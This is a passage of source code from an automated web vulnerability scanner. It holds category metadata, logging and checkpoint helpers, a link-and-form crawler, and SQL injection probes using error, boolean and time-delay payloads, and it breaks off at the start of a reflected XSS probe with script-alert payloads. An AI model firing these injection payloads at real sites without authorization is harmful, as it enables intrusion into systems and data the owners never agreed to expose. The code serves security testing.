"http2_vulns":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-770","cvss":7.5,"wstg":"WSTG-CONF-12","asvs":"V14.1","biz":"HTTP/2 vulnerabilities enable header injection, DoS or request smuggling attacks"},
"cve_scan":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-1035","cvss":7.5,"wstg":"WSTG-INFO-02","asvs":"V14.2","biz":"Known CVE vulnerabilities in server software may be exploitable without patching"},
"s3_brute":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-312","cvss":7.5,"wstg":"WSTG-CONF-10","asvs":"V14.4","biz":"Public S3 buckets may expose sensitive data or permit unauthorized file uploads"},
"wayback_urls":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-200","cvss":5.3,"wstg":"WSTG-INFO-02","asvs":"V14.3","biz":"Historical URLs may reveal deprecated endpoints, debug paths or sensitive data"},
"param_discover":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-200","cvss":5.3,"wstg":"WSTG-INFO-07","asvs":"V13.1","biz":"Hidden parameters may expose unintended functionality or bypass security controls"},
"race_condition":{"owasp":"A04:2021","owasp_name":"Insecure Design","cwe":"CWE-362","cvss":8.1,"wstg":"WSTG-BUSL-09","asvs":"V11.1","biz":"Race conditions enable TOCTOU attacks, double-spend or privilege escalation"},
"nosql_inject":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-943","cvss":9.8,"wstg":"WSTG-INPV-01","asvs":"V5.4","biz":"NoSQL injection enables authentication bypass and unrestricted data access"},
"sspp":{"owasp":"A08:2021","owasp_name":"Software and Data Integrity Failures","cwe":"CWE-1321","cvss":8.1,"wstg":"WSTG-INPV-11","asvs":"V5.4","biz":"Server-side prototype pollution corrupts shared objects enabling RCE or privilege escalation"},
"oob_blind":{"owasp":"A10:2021","owasp_name":"Server-Side Request Forgery","cwe":"CWE-918","cvss":7.5,"wstg":"WSTG-INPV-19","asvs":"V10.3","biz":"OOB blind vulnerabilities exfiltrate data via DNS or HTTP out-of-band channels"},
"file_upload":{"owasp":"A04:2021","owasp_name":"Insecure Design","cwe":"CWE-434","cvss":9.8,"wstg":"WSTG-BUSL-08","asvs":"V12.2","biz":"Unrestricted file upload enables webshell deployment and remote code execution"},
"postmessage":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-345","cvss":6.5,"wstg":"WSTG-CLNT-10","asvs":"V13.2","biz":"PostMessage without origin validation enables cross-origin data theft or UI redress"},
"acct_enum":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-204","cvss":5.3,"wstg":"WSTG-IDNT-04","asvs":"V2.9","biz":"Account enumeration aids targeted attacks by revealing valid usernames via response differences"},
"login_brute":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-307","cvss":9.8,
        "biz": "Weak or default credentials on login forms allow attackers to gain unauthorized access through automated brute-force, credential stuffing, or password spray attacks — bypassing authentication entirely.","wstg": "WSTG-ATHN-03","asvs": "ASVS-2.2.1"},
# ── v11.8: Threat Intelligence API categories ────────────────────
"threat_intel":{"owasp":"A09:2021","owasp_name":"Security Logging and Monitoring Failures","cwe":"CWE-693","cvss":8.5,
        "wstg":"WSTG-INFO-01","asvs":"V7.2",
        "biz":"External threat intelligence confirms the target is flagged as malicious or abusive — indicating active exploitation, blacklisting, or compromise."},
"shodan_intel":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-16","cvss":7.5,
        "wstg":"WSTG-CONF-01","asvs":"V14.4",
        "biz":"Shodan passive scan reveals exposed services, open ports and known CVEs on the target IP — attackers use this data to plan exploits."},
"zap_scan":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-200","cvss":7.5,
        "wstg":"WSTG-INFO-01","asvs":"V14.4",
        "biz":"OWASP ZAP automated scan detected vulnerabilities — findings are verified by an industry-standard open-source security scanner."},
"msf_scan":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-16","cvss":7.0,
        "wstg":"WSTG-CONF-01","asvs":"V14.4",
        "biz":"Metasploit auxiliary scan detected exposed services and misconfigurations that could be leveraged by attackers."},
"traffic_capture":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-319","cvss":6.5,
        "wstg":"WSTG-CRYP-01","asvs":"V9.1",
        "biz":"Network traffic analysis revealed unencrypted or sensitive data in transit — exposing credentials or session tokens to interception."},
"openvas_scan":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-200","cvss":8.0,
        "wstg":"WSTG-INFO-01","asvs":"V14.4",
        "biz":"OpenVAS network vulnerability scan identified known CVEs and service vulnerabilities on the target infrastructure."},
"llm_triage":    {"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-693","cvss":0.0,
    "wstg":"N/A","asvs":"N/A","biz_impact":"AI-assisted triage reduces false positives and prioritizes critical findings for faster remediation."},
"openapi_scan":  {"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-200","cvss":6.0,
    "wstg":"WSTG-INFO-02","asvs":"ASVS 3.5","biz_impact":"OpenAPI-discovered endpoints may expose undocumented or unauthenticated API routes."},
"http_smuggling":{"owasp":"A02:2021","owasp_name":"Cryptographic Failures","cwe":"CWE-444","cvss":8.1,
    "wstg":"WSTG-INPV-15","asvs":"ASVS 5.3","biz_impact":"Request smuggling enables cache poisoning, authentication bypass, WAF bypass, and XSS/SSRF escalation across all users."},
"backup_files":{"owasp":"A05:2021","owasp_name":"Security Misconfiguration","cwe":"CWE-538","cvss":7.5,
    "wstg":"WSTG-CONF-04","asvs":"ASVS 2.9","biz_impact":"Exposed backup/config files can leak credentials, source code, and DB dumps — leading to full system compromise."},
"email_security":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-290","cvss":6.5,
    "wstg":"WSTG-CONF-07","asvs":"ASVS 2.5","biz_impact":"Missing SPF/DKIM/DMARC allows phishing and Business Email Compromise (BEC) attacks impersonating the organization."},
"nessus_scan":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-200","cvss":8.5,
        "wstg":"WSTG-INFO-01","asvs":"V14.4",
        "biz":"Nessus comprehensive vulnerability scan identified critical security issues requiring immediate remediation."},
"attack_chains":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-693","cvss":9.5,
        "wstg":"WSTG-ATHZ-01","asvs":"ASVS-4.1.1",
        "biz":"Multiple vulnerabilities chained together create a critical attack path allowing full system compromise, data breach, or complete account takeover with minimal attacker skill required."},
    "deep_subdomain":{"owasp":"A01:2021","owasp_name":"Broken Access Control","cwe":"CWE-200","cvss":0.0,
        "wstg":"WSTG-INFO-04","asvs":"ASVS-14.2.3",
        "biz":"Each discovered subdomain may host outdated apps or services with weaker security controls."},
    "rate_bypass":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-307","cvss":7.5,
        "wstg":"WSTG-ATHN-03","asvs":"ASVS-2.2.1",
        "biz":"Rate limit bypass allows unlimited brute-force attacks, account takeover, and API abuse at scale."},
    "mfa_bypass":{"owasp":"A07:2021","owasp_name":"Identification and Authentication Failures","cwe":"CWE-287","cvss":9.1,
        "wstg":"WSTG-ATHN-06","asvs":"ASVS-2.8.1",
        "biz":"Bypassing MFA completely removes the second layer of authentication — attacker only needs a stolen password to take over any account."},
    "blind_sqli":{"owasp":"A03:2021","owasp_name":"Injection","cwe":"CWE-89","cvss":9.8,
        "wstg":"WSTG-INPV-05","asvs":"ASVS-5.3.4",
        "biz":"Time-based blind SQL injection allows full database extraction without any visible error — attacker can read all data silently."},
    "cve_exploit":{"owasp":"A06:2021","owasp_name":"Vulnerable and Outdated Components","cwe":"CWE-1035","cvss":9.8,
        "wstg":"WSTG-CONF-01","asvs":"ASVS-14.2.1",
        "biz":"Known CVEs with public exploits allow any attacker to compromise your system using automated tools — no advanced skill required."},
}

CAT_TITLES = {
    "waf":      ("🛡",  "WAF Detection"),
    "ports":    ("🔍",  "Open Ports"),
    "subdomains":("🔎", "Subdomains"),
    "headers":  ("🔒",  "Security Headers"),
    "methods":  ("⚙",   "HTTP Methods"),
    "sqli":     ("💉",  "SQL Injection"),
    "xss":      ("🧨",  "Cross-Site Scripting"),
    "lfi":      ("📂",  "Local File Inclusion"),
    "ssrf":     ("🔄",  "SSRF"),
    "xxe":      ("📄",  "XXE Injection"),
    "redirect": ("↗",   "Open Redirect"),
    "cors":     ("🌍",  "CORS Misconfiguration"),
    "sensitive":("📁",  "Sensitive Files"),
    "dirs":     ("📂",  "Directories Found"),
    "ssl":      ("🔐",  "SSL/TLS"),
    "tech":     ("🔬",  "Technology Detected"),
    "cookies":  ("🍪",  "Cookie Issues"),
    "csrf":     ("🛡",  "CSRF"),
    "privesc":  ("⚡",  "Privilege Escalation"),
    "ssti":     ("🧪",  "SSTI Injection"),
    "cmdi":     ("💻",  "Command Injection"),
    "jwt":      ("🔑",  "JWT Vulnerabilities"),
    "ratelimit":("⏱",  "Rate Limiting"),
    "authn_bypass":("🔓","Auth Bypass"),
    "graphql":  ("📡",  "GraphQL Testing"),
    "post_inject":("📮", "POST Injection"),
    "stored_xss": ("💾", "Stored XSS"),
    "hostheader": ("🏠", "Host Header Injection"),
    "crlf":       ("↩",  "CRLF Injection"),
    "idor":       ("🔢", "IDOR"),
    "subdomain_takeover":("⚠","Subdomain Takeover"),
    "dns_axfr":   ("📡", "DNS Zone Transfer"),
    "smuggling":  ("📨", "HTTP Request Smuggling"),
    # Phase 2b — v10.0
    "oauth2":      ("🔑", "OAuth 2.0"),
    "hpp":         ("🔀", "HTTP Parameter Pollution"),
    "cache_poison":("💾", "Cache Poisoning"),
    "proto_poll":  ("🧬", "Prototype Pollution"),
    "deserial":    ("📦", "Deserialization"),
    "api_sec":     ("📡", "API Security"),
    "biz_logic":   ("🏦", "Business Logic"),
    # Phase 2c — v11.0
    "websocket":   ("🔌", "WebSocket Security"),
    "saml":        ("🔐", "SAML Misconfiguration"),
    "otp_bypass":  ("🔑", "2FA/OTP Bypass"),
    "path_norm":   ("📂", "Path Normalization"),
    "email_inject":("📧", "Email Header Injection"),
    "dep_confusion":("📦","Dependency Confusion"),
    "dom_xss":     ("🧨", "DOM-based XSS"),
    "ip_info":     ("🌍", "IP Info"),
    # Phase 1 OSINT — v11.3
    "osint_email": ("📧", "OSINT — Email Harvest"),
    "osint_dns":   ("🔎", "OSINT — DNS Intelligence"),
    "osint_dorks": ("🔍", "OSINT — Google Dorks"),
    "osint_breach":("💥", "OSINT — Data Breach"),
    "osint_github":("🐙", "OSINT — GitHub Exposure"),
    "osint_js":    ("📜", "OSINT — JS Secrets"),
    "default_creds":  ("🔑", "Default Credentials"),
    "srv_hardening":  ("🔩", "Server Hardening & CGI"),
    "info_disclosure":("📰", "Information Disclosure"),
    "zap_passive":    ("🔬", "ZAP-style Passive Analysis"),
    "cloud_bucket":    ("☁️",  "Cloud Storage Exposure"),
    "mass_assignment": ("📦",  "Mass Assignment"),
    "acct_takeover":   ("🔐",  "Account Takeover"),
    "redos":           ("⏱️",  "RegEx DoS (ReDoS)"),
    "clickjacking":    ("🖱️",  "Clickjacking"),
    "jsonp_inject":    ("🔗",  "JSONP Injection"),
    "css_inject":      ("🎨",  "CSS Injection"),
    "http2_vulns":     ("🌐",  "HTTP/2 Vulnerabilities"),
    "cve_scan":        ("📋",  "CVE Scan (Technology)"),
    "s3_brute":        ("🪣",  "S3 Bucket Brute-Force"),
    "wayback_urls":    ("🕰️",  "Wayback / Archive URLs"),
    "param_discover":  ("🔎",  "Parameter Discovery"),
    "race_condition":  ("🏁",  "Race Condition"),
    "nosql_inject":    ("💉",  "NoSQL Injection"),
    "sspp":            ("🔗",  "Server-Side Prototype Pollution"),
    "oob_blind":       ("📡",  "OOB Blind SSRF/XXE"),
    "file_upload":     ("📁",  "Malicious File Upload"),
    "postmessage":     ("💬",  "PostMessage / Browser Storage"),
    "acct_enum":       ("👤",  "Account Enumeration"),
    "login_brute":     ("🔑",  "Expert Login Brute-Force"),
    # v11.8: Threat Intelligence API
    "threat_intel":    ("🛡️",  "Threat Intelligence (VirusTotal/AbuseIPDB/URLScan)"),
    "shodan_intel":    ("🌐",  "Shodan Intelligence (Ports/CVEs/Services)"),
    "zap_scan":        ("🕷️",  "OWASP ZAP Automated Scan"),
    "msf_scan":        ("🎯",  "Metasploit HTTP Auxiliary Scan"),
    "traffic_capture": ("📡",  "Network Traffic Analysis (tshark)"),
    "openvas_scan":    ("🔬",  "OpenVAS Vulnerability Scan"),
    "nessus_scan":     ("🩺",  "Nessus Vulnerability Scan"),
    "llm_triage":      ("🤖",  "AI LLM Triage & False-Positive Analysis"),
    "openapi_scan":    ("📋",  "OpenAPI/Swagger Endpoint Discovery"),
    "http_smuggling":  ("🚢",  "HTTP Request Smuggling"),
    "backup_files":    ("🗄️",  "Backup & Sensitive File Discovery"),
    "email_security":  ("📧",  "Email Security (SPF / DKIM / DMARC)"),
    "attack_chains":   ("⛓",   "Attack-Chain Correlation"),
    "deep_subdomain":  ("🔍",  "Deep Subdomain Brute-Force"),
    "rate_bypass":     ("⏱",   "Rate Limit Bypass"),
    "mfa_bypass":      ("🔐",  "2FA/MFA Bypass"),
    "blind_sqli":      ("⏳",  "Blind SQLi — Time-Based"),
    "cve_exploit":     ("📋",  "CVE Exploit Check"),
}

# ─── Terminal UI ───────────────────────────────────────────────────
def _log(tag, col, msg, sev=None):
    if QUIET and tag in ("INFO   ", "WARN   "):
        with _lock:
            LOG.append(f"[Q] {tag} {msg}")
        return
    ts   = datetime.datetime.now().strftime("%H:%M:%S")
    icon = (SEV_ICON.get(sev,"")+" ") if sev else ""
    line = f"{Fore.WHITE}[{ts}]{Style.RESET_ALL} {col}{tag}{Style.RESET_ALL} {icon}{msg}"
    with _lock:
        print(line)
        LOG.append(f"[{ts}] {tag} {icon}{msg}")

def vlog(msg):
    if not VERBOSE: return
    ts = datetime.datetime.now().strftime("%H:%M:%S")
    line = f"{Fore.WHITE}[{ts}]{Style.RESET_ALL} {Fore.MAGENTA}VERBOSE{Style.RESET_ALL} {msg}"
    with _lock:
        print(line)
        LOG.append(f"[{ts}] VERBOSE {msg}")

def info(m):   _log("INFO   ",Fore.CYAN,m)
def good(m):   _log("FOUND  ",Fore.GREEN+Style.BRIGHT,m)
def warn(m):   _log("WARN   ",Fore.YELLOW,m)
def vuln(m,s): _log("VULN   ",SEV_COLOR.get(s,Fore.RED),m,sev=s)
def err(m):    _log("ERROR  ",Fore.WHITE+Style.DIM,m)

def add(cat, item):
    with _lock:
        FINDINGS[cat].append(item)

def _pass(fut):
    """Silently consume future exceptions (used in parallel scan loops)."""
    try: fut.result()
    except Exception: pass

def _add(title, severity, cat, url, owasp, cwe, description, evidence, cvss_score, recommendation):
    """Convenience wrapper used by v10/v11 modules — builds finding dict and stores it."""
    meta = CAT_META.get(cat, {})
    item = {
        "title":          title,
        "severity":       severity,
        "url":            url,
        "owasp":          owasp or meta.get("owasp",""),
        "cwe":            cwe   or meta.get("cwe",""),
        "description":    description,
        "evidence":       str(evidence)[:300] if evidence else "",
        "cvss":           cvss_score,
        "recommendation": recommendation,
    }
    with _lock:
        FINDINGS[cat].append(item)
    vuln(f"[{cat.upper()}] {title} ({severity})", severity)

def section(title, icon=""):
    bar = "═"*62
    with _lock:
        print(f"\n{Fore.CYAN}{bar}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}  {icon}  {title}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{bar}{Style.RESET_ALL}\n")
        LOG.append(f"\n{'='*62}\n  {icon}  {title}\n{'='*62}")

def progress(cur, tot, label=""):
    if QUIET: return
    if tot == 0: return
    pct  = int(cur/tot*38)
    bar  = "█"*pct + "░"*(38-pct)
    line = f"\r  {Fore.CYAN}[{bar}]{Style.RESET_ALL} {cur}/{tot}  {label[:28]:<28}"
    with _lock:
        sys.stdout.write(line)
        sys.stdout.flush()

def elapsed():
    secs = int(time.time()-START_TIME)
    return f"{secs//60}m {secs%60}s"

def _risk_score():
    score = sum(SEV_SCORE.get(item.get("severity","Info"),0)
                for items in FINDINGS.values() for item in items)
    return min(score,100)

def _sev_counts():
    c = {s:0 for s in SEV_ICON}
    for items in FINDINGS.values():
        for item in items:
            s = item.get("severity","Info")
            if s in c: c[s] += 1
    return c

def _total():
    return sum(len(v) for v in FINDINGS.values())

# ─── Checkpoint helpers ────────────────────────────────────────────
def _save_checkpoint():
    if not CHECKPOINT_FILE: return
    try:
        state = {
            "findings": {k: list(v) for k, v in FINDINGS.items()},
            "completed_modules": SCAN_STATE.get("completed_modules", []),
            "timestamp": datetime.datetime.now().isoformat()
        }
        with open(CHECKPOINT_FILE, "w", encoding="utf-8") as f:
            json.dump(state, f, indent=2, default=str)
        vlog(f"Checkpoint saved: {CHECKPOINT_FILE}")
    except Exception as ex:
        err(f"Checkpoint save failed: {ex}")

def _load_checkpoint(path):
    try:
        with open(path, encoding="utf-8") as f:
            state = json.load(f)
        for cat, items in state.get("findings", {}).items():
            FINDINGS[cat] = items
        SCAN_STATE["completed_modules"] = state.get("completed_modules", [])
        completed = SCAN_STATE["completed_modules"]
        good(f"Resumed from checkpoint: {path}")
        if completed:
            good(f"Skipping already-completed modules: {', '.join(completed)}")
        return True
    except Exception as ex:
        err(f"Checkpoint load failed: {ex}")
        return False

def _module_done(name):
    with _lock:
        if name not in SCAN_STATE["completed_modules"]:
            SCAN_STATE["completed_modules"].append(name)
    _save_checkpoint()

def _module_skip(name):
    # Resume checkpoint: already done
    if name in SCAN_STATE.get("completed_modules", []):
        return True
    # Scope filter: --scope flag set and this module not in scope
    if SCAN_SCOPE and name not in SCAN_SCOPE:
        return True
    return False

# ─── HTTP Session (connection pool for speed) ─────────────────────
_sess = requests.Session()
_sess.headers.update({"User-Agent": UA})
_sess.verify = False
_adapter = requests.adapters.HTTPAdapter(
    pool_connections=50,
    pool_maxsize=100,
    max_retries=0,
)
_sess.mount("http://",  _adapter)
_sess.mount("https://", _adapter)

# ─── Aliases used by later scan modules ───────────────────────────
# Several scan/notification modules reference short aliases that were
# never defined at module scope. Define them here so those modules work:
#   SESSION — the shared requests.Session (connection pool)
#   _up     — urllib.parse.urlparse
#   _ue     — urllib.parse.quote (URL-encode a single value)
#   _ur     — urllib.request (used by Telegram/Slack/webhook senders)
# Note: a couple of LLM helpers locally rebind _ur/_ue to
# urllib.request/urllib.error inside their own scope; those local
# imports shadow these globals, so there is no conflict.
import urllib.request as _ur
SESSION = _sess
_up = urlparse
_ue = quote
PROXY = None          # set from --proxy in main(); used by fresh-session helpers

_rate_lock = threading.Lock()

def rget(url, **kw):
    delay = max(RATE, RATE_DELAY)
    if delay > 0:
        with _rate_lock:
            gap = delay - (time.time() - _last_req[0])
            if gap > 0: time.sleep(gap)
            _last_req[0] = time.time()
    kw.setdefault("timeout", TIMEOUT)
    kw.setdefault("allow_redirects", True)
    vlog(f"GET {url[:80]}")
    return _sess.get(url, **kw)

def rpost(url, **kw):
    delay = max(RATE, RATE_DELAY)
    if delay > 0:
        with _rate_lock:
            gap = delay - (time.time() - _last_req[0])
            if gap > 0: time.sleep(gap)
            _last_req[0] = time.time()
    kw.setdefault("timeout", TIMEOUT)
    vlog(f"POST {url[:80]}")
    return _sess.post(url, **kw)

# ─── Endpoint discovery for injection modules ─────────────────────
# The injection scanners (SQLi/XSS/open-redirect/SSRF) originally tested
# only the entry URL's own query string. Real targets usually expose
# vulnerable parameters on *linked* endpoints (e.g. /product?id=,
# /search?q=, /go?url=). This helper does a small, cached depth-1 crawl
# of the entry page — plus any endpoints the full crawler already found
# (CRAWLED_*) — and returns concrete injectable targets so every
# injection module can test the endpoints that actually take input.
_DISCOVERY_CACHE = {}

def discover_injectable(url, max_pages=40):
    """Return {'get': [(endpoint_url, {param: value})], 'forms': [{url, method, params}]}.
    Cached per target. Never raises."""
    try:
        base_key = urlparse(url)._replace(query="", fragment="").geturl()
    except Exception:
        base_key = url
    if base_key in _DISCOVERY_CACHE:
        return _DISCOVERY_CACHE[base_key]

    from html.parser import HTMLParser

    class _P(HTMLParser):
        def __init__(self):
            super().__init__()
            self.links, self.forms, self._f = [], [], None
        def handle_starttag(self, tag, attrs):
            a = dict(attrs)
            if tag == "a" and a.get("href"):
                self.links.append(a["href"])
            elif tag == "form":
                self._f = {"method": a.get("method", "get").upper(),
                           "action": a.get("action", ""), "inputs": []}
            elif tag in ("input", "textarea", "select") and self._f is not None:
                if a.get("name") and a.get("type", "text").lower() not in ("submit", "button", "image", "reset"):
                    self._f["inputs"].append(a["name"])
        def handle_endtag(self, tag):
            if tag == "form" and self._f is not None:
                self.forms.append(self._f); self._f = None

    try:
        p0 = urlparse(url)
        domain = p0.netloc
    except Exception:
        domain = ""

    get_targets = {}   # endpoint_url(no query) + sorted params  ->  (endpoint_url, {param:value})
    forms = []

    def _add_get(abs_url):
        pu = urlparse(abs_url)
        q = parse_qs(pu.query)
        if not q:
            return
        key = pu._replace(query="", fragment="").geturl() + "?" + ",".join(sorted(q))
        if key not in get_targets:
            get_targets[key] = (pu._replace(fragment="").geturl(),
                                {k: (v[0] if v else "1") for k, v in q.items()})

    def _add_form(action_url, method, params):
        params = [x for x in params if x]
        if not params:
            return
        key = (method, action_url, tuple(sorted(params)))
        if key not in [(f["method"], f["url"], tuple(sorted(f["params"]))) for f in forms]:
            forms.append({"url": action_url, "method": method, "params": params})

    # If the entry URL itself carries params, that is a target too.
    _add_get(url)

    visited, to_visit = set(), [url]
    while to_visit and len(visited) < max_pages:
        cur = to_visit.pop(0)
        if cur in visited:
            continue
        visited.add(cur)
        try:
            r = rget(cur, timeout=TIMEOUT, allow_redirects=True)
            if "text/html" not in r.headers.get("Content-Type", "").lower():
                continue
            parser = _P(); parser.feed(r.text)
        except Exception:
            continue
        for href in parser.links:
            try:
                ab = urljoin(cur, href).split("#")[0]
            except Exception:
                continue
            pu = urlparse(ab)
            if pu.netloc != domain:
                continue
            _add_get(ab)
            # follow same-domain pages (depth-1 breadth) to find more params
            if ab not in visited and len(visited) + len(to_visit) < max_pages:
                to_visit.append(ab)
        for f in parser.forms:
            try:
                action = urljoin(cur, f["action"]) if f["action"] else cur
            except Exception:
                action = cur
            if urlparse(action).netloc == domain or not f["action"]:
                _add_form(action, f["method"], f["inputs"])

    # Merge anything the dedicated crawler already recorded.
    try:
        for u, names in list(globals().get("CRAWLED_PARAMS", {}).items()):
            pu = urlparse(u)
            key = pu._replace(query="", fragment="").geturl() + "?" + ",".join(sorted(names))
            if key not in get_targets:
                get_targets[key] = (u, {n: "1" for n in names})
        for f in list(globals().get("CRAWLED_FORMS", [])):
            _add_form(f.get("url", url), f.get("method", "GET"), f.get("params", []))
    except Exception:
        pass

    result = {"get": list(get_targets.values()), "forms": forms, "pages": sorted(visited)}
    _DISCOVERY_CACHE[base_key] = result
    return result


# ─── Discovered-endpoint injection probes (low false-positive) ────
# Each probe tests the concrete endpoints found by discover_injectable()
# with differential / sentinel checks so a finding is evidence-backed.

_SQL_ERR_SIGS = [
    "sql syntax", "mysql_fetch", "you have an error in your sql", "warning: mysql",
    "unclosed quotation mark", "quoted string not properly terminated",
    "unterminated quoted string", "pg_query", "pg_exec", "syntax error at or near",
    "sqlite_", "sqlite3.", "unrecognized token", "no such column", "ora-0",
    "odbc", "native client", "incorrect syntax near", "mysqli", "sqlstate",
    "psycopg2", "sql error", "database error", "operationalerror", "programmingerror",
]

def _ep_request(endpoint_url, params, inject_param, payload, method="GET", timeout=None):
    """Request an endpoint with payload placed in inject_param. Returns response or None."""
    data = dict(params)
    data[inject_param] = payload
    try:
        if method == "POST":
            return rpost(endpoint_url.split("?")[0], data=data,
                         timeout=timeout or TIMEOUT, allow_redirects=False)
        pu = urlparse(endpoint_url)
        tu = pu._replace(query=urlencode(data, doseq=True)).geturl()
        return rget(tu, timeout=timeout or TIMEOUT, allow_redirects=False)
    except Exception:
        return None


def _iter_injection_points(url):
    """Yield (endpoint_url, params_dict, param_name, method) for every discovered input."""
    disc = discover_injectable(url)
    for ep, params in disc["get"]:
        for pname in params:
            yield ep, params, pname, "GET"
    for f in disc["forms"]:
        base = {p: "test" for p in f["params"]}
        for pname in f["params"]:
            yield f["url"], base, pname, f.get("method", "GET")


def probe_sqli_targets(url):
    """Differential error-based + time-based SQLi on discovered endpoints."""
    found = False
    seen = set()
    for ep, params, pname, method in _iter_injection_points(url):
        sig = (ep.split("?")[0], pname, method)
        if sig in seen:
            continue
        seen.add(sig)
        clean = params.get(pname, "1") or "1"
        base = _ep_request(ep, params, pname, clean, method)
        if base is None:
            continue
        base_low = base.text.lower()
        base_len = len(base.text)
        # Error-based (differential: signature must be absent from the clean response)
        for pl in ("'", "\"", "')", "' OR '1'='1", "1'\"`"):
            r = _ep_request(ep, params, pname, str(clean) + pl, method)
            if r is None:
                continue
            low = r.text.lower()
            hit = next((s for s in _SQL_ERR_SIGS if s in low and s not in base_low), None)
            if hit:
                found = True
                loc = f"{method} {ep.split('?')[0]} [{pname}]"
                vuln(f"SQLi (error-based) {loc} — DB error '{hit}' only after injecting {pl!r}", "Critical")
                add("sqli", {"param": pname, "payload": pl, "db_type": "Error-based",
                    "confirmed": True, "severity": "Critical",
                    "title": f"SQL Injection — Error-based CONFIRMED [{pname}]",
                    "description": f"Injecting {pl!r} into '{pname}' at {ep.split('?')[0]} ({method}) "
                                   f"triggered DB error signature '{hit}' absent from the clean response.",
                    "recommendation": "Use parameterized queries / prepared statements. Never concatenate input into SQL.",
                    "url": ep.split("?")[0],
                    "evidence": f"Error signature '{hit}' appeared only after injection of {pl!r} in '{pname}'.",
                    "curl_cmd": f"curl -s '{ep.split('?')[0]}?{pname}={quote(str(clean)+pl)}'"})
                break
        if found:
            continue
        # Boolean-based blind: a TRUE condition should render like the clean page
        # while a FALSE condition renders differently. Two independent pairs must
        # agree, so a page that merely varies on its own cannot trigger this.
        import difflib
        def _sim(a, b):
            return difflib.SequenceMatcher(None, a[:3000], b[:3000]).ratio()
        _bool_ctx = [
            ("string", "' AND '1'='1'-- -", "' AND '1'='2'-- -", "' AND '8'='8'-- -", "' AND '8'='9'-- -"),
            ("numeric", " AND 1=1", " AND 1=2", " AND 8=8", " AND 8=9"),
        ]
        for ctx, t1, f1, t2, f2 in _bool_ctx:
            rt1 = _ep_request(ep, params, pname, str(clean) + t1, method)
            rf1 = _ep_request(ep, params, pname, str(clean) + f1, method)
            if rt1 is None or rf1 is None:
                continue
            if not (_sim(base.text, rt1.text) > 0.95 and _sim(base.text, rf1.text) < 0.90
                    and _sim(rt1.text, rf1.text) < 0.90):
                continue
            # Confirm with a second, different constant pair before reporting.
            rt2 = _ep_request(ep, params, pname, str(clean) + t2, method)
            rf2 = _ep_request(ep, params, pname, str(clean) + f2, method)
            if rt2 is None or rf2 is None:
                continue
            if _sim(base.text, rt2.text) > 0.95 and _sim(rt2.text, rf2.text) < 0.90:
                found = True
                loc = f"{method} {ep.split('?')[0]} [{pname}]"
                vuln(f"Blind SQLi (boolean-based, {ctx}) {loc} — TRUE/FALSE pages differ consistently", "Critical")
                add("sqli", {"param": pname, "payload": f"{t1} / {f1}", "db_type": f"Blind/Boolean ({ctx})",
                    "confirmed": True, "severity": "Critical",
                    "title": f"Blind SQL Injection — Boolean-based CONFIRMED [{pname}]",
                    "description": f"At {ep.split('?')[0]} ({method}), parameter '{pname}' alters the query logic: a "
                                   f"TRUE condition ({t1.strip()}) returns the normal page while a FALSE condition "
                                   f"({f1.strip()}) returns a different page, confirmed with a second constant pair.",
                    "recommendation": "Use parameterized queries / prepared statements. Never concatenate input into SQL.",
                    "url": ep.split("?")[0],
                    "evidence": f"sim(base,TRUE)>0.95, sim(base,FALSE)<0.90 for two independent pairs in {ctx} context.",
                    "curl_cmd": f"curl -s '{ep.split('?')[0]}?{pname}={quote(str(clean)+t1)}'  # vs  {quote(str(clean)+f1)}"})
                break
        if found:
            continue
        # Time-based (MySQL/MSSQL/PG) — delta over a measured baseline
        try:
            t0 = time.time(); _ep_request(ep, params, pname, clean, method, timeout=TIMEOUT); b_time = time.time() - t0
        except Exception:
            b_time = 1.0
        for pl in ("' AND SLEEP(4)-- -", "1 AND SLEEP(4)", "'; WAITFOR DELAY '0:0:4'-- -",
                   "' AND (SELECT 1 FROM PG_SLEEP(4))-- -"):
            t0 = time.time()
            r = _ep_request(ep, params, pname, str(clean) + pl, method, timeout=max(TIMEOUT, 12))
            dt = time.time() - t0
            if r is not None and dt - b_time > 3.0:
                found = True
                loc = f"{method} {ep.split('?')[0]} [{pname}]"
                vuln(f"Blind SQLi (time-based) {loc} — +{dt-b_time:.1f}s over baseline", "Critical")
                add("sqli", {"param": pname, "payload": pl, "db_type": "Blind/Time-based",
                    "confirmed": True, "severity": "Critical",
                    "title": f"Blind SQL Injection — Time-based CONFIRMED [{pname}]",
                    "description": f"Injecting a sleep payload into '{pname}' at {ep.split('?')[0]} delayed the "
                                   f"response to {dt:.1f}s (baseline {b_time:.1f}s).",
                    "recommendation": "Use parameterized queries. Apply input validation and a WAF.",
                    "url": ep.split("?")[0],
                    "evidence": f"Baseline {b_time:.1f}s vs injected {dt:.1f}s (+{dt-b_time:.1f}s) for '{pname}'."})
                break
    return found


def probe_xss_targets(url):
    """Reflected XSS: inject a unique unescaped marker and verify it reflects literally."""
    found = False
    marker = "wsx9z1"
    payloads = [f"{marker}<svg/onload=alert(1)>", f"{marker}\"><img src=x onerror=alert(1)>",
                f"{marker}'><script>alert(1)</script>"]
    seen = set()
    for ep, params, pname, method in _iter_injection_points(url):
